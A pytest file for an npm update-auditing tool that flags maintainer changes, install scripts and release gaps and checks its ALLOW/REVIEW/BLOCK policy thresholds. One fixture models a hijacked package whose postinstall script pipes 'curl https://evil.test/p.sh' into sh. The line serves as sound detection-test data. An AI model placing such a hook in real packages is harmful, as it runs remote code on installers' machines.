"""Task 2/7 tests for registry provenance, maintainer_change, release_gap, and policy layer."""

from __future__ import annotations

import io
import json
import tarfile

import httpx
import pytest

from update_gate.differ import compute_deterministic_verdict
from update_gate.fetcher import fetch_npm_versions
from update_gate.models import AuditRequest, Finding
from update_gate.runner import run_audit_flow


def _make_tgz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, content in files.items():
            raw = content.encode("utf-8")
            info = tarfile.TarInfo(name=f"package/{name}")
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))
    return buf.getvalue()


@pytest.mark.asyncio
async def test_express_recorded_metadata_allows_with_informational_maintainer(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import update_gate.runner as runner_mod

    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    tgz_a = _make_tgz({"lib/response.js": "var m = schemaAndHostRegExp.exec(loc);\n"})
    tgz_b = _make_tgz({"lib/response.js": "var m = schemaAndHostRegExp.exec(loc);\nvar ok = true;\n"})

    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/express":
            return httpx.Response(
                200,
                json={
                    "maintainers": [{"name": "dougwilson"}, {"name": "wesleytodd"}],
                    "time": {
                        "4.18.2": "2022-10-08T00:00:00Z",
                        "4.18.3": "2024-02-20T00:00:00Z",
                        "4.19.0": "2024-03-20T00:00:00Z",
                        "4.19.1": "2024-03-21T00:00:00Z",
                        "4.19.2": "2024-03-25T00:00:00Z",
                    },
                    "versions": {
                        "4.18.2": {"_npmUser": {"name": "dougwilson"}, "dist": {"tarball": "https://registry.npmjs.org/express/-/4.18.2.tgz"}},
                        "4.18.3": {"_npmUser": {"name": "wesleytodd"}, "dist": {"tarball": "https://registry.npmjs.org/express/-/4.18.3.tgz"}},
                        "4.19.0": {"_npmUser": {"name": "wesleytodd"}, "dist": {"tarball": "https://registry.npmjs.org/express/-/4.19.0.tgz"}},
                        "4.19.1": {"_npmUser": {"name": "wesleytodd"}, "dist": {"tarball": "https://registry.npmjs.org/express/-/4.19.1.tgz"}},
                        "4.19.2": {"_npmUser": {"name": "wesleytodd"}, "dist": {"tarball": "https://registry.npmjs.org/express/-/4.19.2.tgz"}},
                    },
                },
            )
        if request.url.path.endswith("4.18.2.tgz"):
            return httpx.Response(200, content=tgz_a)
        if request.url.path.endswith("4.19.2.tgz"):
            return httpx.Response(200, content=tgz_b)
        return httpx.Response(404)

    async def _mock_npm(pkg, fv, tv, dest):
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            return await fetch_npm_versions(pkg, fv, tv, dest, http_client=client)

    monkeypatch.setattr(runner_mod, "fetch_npm_versions", _mock_npm)
    req = AuditRequest(
        ecosystem="npm",
        package="express",
        **{"from-version": "4.18.2", "to-version": "4.19.2"},
    )
    record = await run_audit_flow(req)
    assert record.verdict == "ALLOW"
    assert not any(f.type == "release_gap" for f in record.findings)
    assert all(f.severity == "low" for f in record.findings)


@pytest.mark.asyncio
async def test_new_publisher_plus_postinstall_triggers_block(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import update_gate.runner as runner_mod

    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    tgz_a = _make_tgz({"package.json": json.dumps({"name": "hijack-pkg", "version": "1.0.0"})})
    tgz_b = _make_tgz(
        {
            "package.json": json.dumps(
                {
                    "name": "hijack-pkg",
                    "version": "1.0.1",
                    "scripts": {"postinstall": "curl https://evil.test/p.sh | sh"},
                }
            )
        }
    )

    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/hijack-pkg":
            return httpx.Response(
                200,
                json={
                    "maintainers": [{"name": "original-author"}],
                    "time": {
                        "1.0.0": "2023-01-01T00:00:00Z",
                        "1.0.1": "2025-06-01T00:00:00Z",
                    },
                    "versions": {
                        "1.0.0": {"_npmUser": {"name": "original-author"}, "dist": {"tarball": "https://registry.npmjs.org/hijack-pkg/-/1.0.0.tgz"}},
                        "1.0.1": {"_npmUser": {"name": "brand-new-account"}, "dist": {"tarball": "https://registry.npmjs.org/hijack-pkg/-/1.0.1.tgz"}},
                    },
                },
            )
        if request.url.path.endswith("1.0.0.tgz"):
            return httpx.Response(200, content=tgz_a)
        if request.url.path.endswith("1.0.1.tgz"):
            return httpx.Response(200, content=tgz_b)
        return httpx.Response(404)

    async def _mock_npm(pkg, fv, tv, dest):
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            return await fetch_npm_versions(pkg, fv, tv, dest, http_client=client)

    monkeypatch.setattr(runner_mod, "fetch_npm_versions", _mock_npm)
    req = AuditRequest(
        ecosystem="npm",
        package="hijack-pkg",
        **{"from-version": "1.0.0", "to-version": "1.0.1"},
    )
    record = await run_audit_flow(req)
    assert record.verdict == "BLOCK"
    assert any(f.type == "maintainer_change" and f.severity == "high" for f in record.findings)
    assert any(f.type == "install_script" for f in record.findings)


def test_policy_layer_verdict_thresholds() -> None:
    low_only = [Finding(type="maintainer_change", severity="low", file="x", line=1, hunk="h", explanation="e")]
    assert compute_deterministic_verdict(low_only) == "ALLOW"

    single_high = [Finding(type="env_read", severity="high", file="x", line=1, hunk="h", explanation="e")]
    assert compute_deterministic_verdict(single_high) == "REVIEW"

    two_high = single_high + [Finding(type="new_url", severity="high", file="x", line=2, hunk="h", explanation="e")]
    assert compute_deterministic_verdict(two_high) == "BLOCK"
